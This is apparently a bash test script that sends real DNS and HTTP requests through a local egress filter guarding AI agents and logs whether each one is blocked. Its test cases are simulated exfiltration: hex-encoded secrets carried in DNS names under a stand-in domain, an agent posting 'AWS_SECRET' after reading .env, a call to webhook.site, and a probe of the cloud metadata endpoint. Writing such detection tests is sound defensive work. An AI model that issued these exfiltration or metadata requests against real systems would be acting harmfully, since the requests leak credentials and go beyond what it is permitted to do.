#!/usr/bin/env bash
# Real DNS queries (dig) and real HTTP requests (curl) through the stick. Prints one line per step.
D="dig @127.0.0.1 -p 5300 +tries=1 +time=3"
dns() { # client qtype name
  out=$($D +subnet=10.0.$(( $1 / 256 )).$(( $1 % 256 ))/32 -t $2 $3 +short 2>&1 | head -1); last=$(tail -1 /tmp/pocket.jsonl)
  echo "dns client=$1 $2 $3 -> $(echo "$last" | python3 -c 'import json,sys; d=json.load(sys.stdin); print(("BLOCK " + ",".join(d["why"])) if d["block"] else "allow", "stick=%dus" % d["stickUs"], "rtt=%dus" % d["rttUs"])') answer=${out:-<none>}"
}
http() { # agent method url
  code=$(curl -s -o /tmp/body -w '%{http_code}/%{http_connect}' -x "http://agent$1:x@127.0.0.1:8899" -X $2 ${4:+--data "$4"} --max-time 10 "$3"); last=$(tail -1 /tmp/pocket.jsonl)
  echo "http agent=$1 $2 $3 -> status=$code $(echo "$last" | python3 -c 'import json,sys; d=json.load(sys.stdin); print(("BLOCK " + ",".join(d["why"])) if d["block"] else "allow", "stick=%dus" % d["stickUs"])')"
}
curl -s 127.0.0.1:8898/reset > /dev/null
echo "== DNS: plain"
dns 1 A github.com
dns 1 A doubleclick.net
dns 1 A ads.doubleclick.net
echo "== DNS: internal lookup, then tunnel-shaped name (exfil via DNS)"
dns 2 A vault.corp.internal
dns 2 A github.com
dns 2 TXT 7265647465616d2d7365637265742d746f6b656e.x7.example.com
echo "== DNS: same tunnel-shaped name, client never looked up an internal name"
dns 3 A 7265647465616d2d7365637265742d746f6b656e.x7.example.com
echo "== DNS: tunnel-shaped name, then TXT"
dns 3 TXT example.com
echo "== DNS: window expiry (8 calls)"
dns 4 A vault.corp.internal
for i in 1 2 3 4 5 6 7 8; do $D +subnet=10.0.0.4/32 example.com +short > /dev/null; done
dns 4 A 7265647465616d2d7365637265742d746f6b656e.x7.example.com
echo "== DNS: adapter 0x1 (temporal rules off), same attack"
curl -s "127.0.0.1:8898/adapter?dns=1&http=7"; echo
dns 5 A vault.corp.internal
dns 5 A 7265647465616d2d7365637265742d746f6b656e.x7.example.com
curl -s "127.0.0.1:8898/adapter?dns=7&http=7"; echo
dns 6 A vault.corp.internal
dns 6 A 7265647465616d2d7365637265742d746f6b656e.x7.example.com
echo "== AGENT: benign agent"
http 1 GET http://httpbin.org/get
http 1 POST http://httpbin.org/post "hello"
echo "== AGENT: reads a secret, then tries to send it out"
http 2 GET http://httpbin.org/anything/.env
http 2 POST http://httpbin.org/post "AWS_SECRET=..."
http 2 GET https://webhook.site/
echo "== AGENT: other agents are not affected"
http 5 POST http://httpbin.org/post "hello"
echo "== AGENT: cloud metadata + blocklisted host"
http 3 GET http://169.254.169.254/latest/meta-data/
http 4 GET https://doubleclick.net/
echo "== AGENT: adapter http=3 (secret egress rule off)"
curl -s "127.0.0.1:8898/adapter?dns=7&http=3"; echo
http 2 POST http://httpbin.org/post "AWS_SECRET=..."
curl -s "127.0.0.1:8898/adapter?dns=7&http=7"; echo
http 2 POST http://httpbin.org/post "AWS_SECRET=..."
curl -s 127.0.0.1:8898/stats; echo
